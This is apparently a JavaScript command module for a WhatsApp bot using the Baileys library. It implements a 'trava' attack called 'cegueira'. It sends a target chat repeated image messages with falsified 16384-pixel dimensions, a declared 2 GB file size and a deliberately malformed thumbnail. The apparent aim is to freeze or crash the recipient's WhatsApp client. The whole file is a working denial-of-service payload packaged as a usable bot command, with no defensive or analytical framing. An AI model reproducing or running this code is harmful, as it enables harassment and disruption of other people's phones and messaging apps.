import { PREFIX } from "../../../config.js";
import { executarTrava, novoId, numero, thumbPodre, THUMB, sleep } from "../../../utils/travaLib.js";

const mod = {
  slug: "cegueira",
  nome: "cegueira",
  async run(sock, jid, opts = {}) {
    const { prepareWAMessageMedia } = await import("baileys");
    const lado = numero(opts, "lado", 16384);
    const rep = Math.min(numero(opts, "rep", 10), 20);

    const up = await prepareWAMessageMedia({ image: THUMB }, { upload: sock.waUploadToServer });

    for (let i = 0; i < rep; i++) {
      await sock.relayMessage(
        jid,
        {
          imageMessage: {
            ...up.imageMessage,
            mimetype: "image/jpeg",
            width: lado,
            height: lado,
            fileLength: 2 ** 31,
            jpegThumbnail: thumbPodre(lado),
            caption: "🦠 cegueira " + i,
          },
        },
        { messageId: novoId() }
      );
      if (i < rep - 1) await sleep(300);
    }
  },
};

export default {
  name: "cegueira",
  description: "Fotos com dimensão mentida e 2 GB declarados, em série.",
  commands: ["cegueira", "trava-cegueira"],
  usage: `${PREFIX}trava cegueira --rep 5`,
  handle: (ctx) => executarTrava(ctx, mod),
};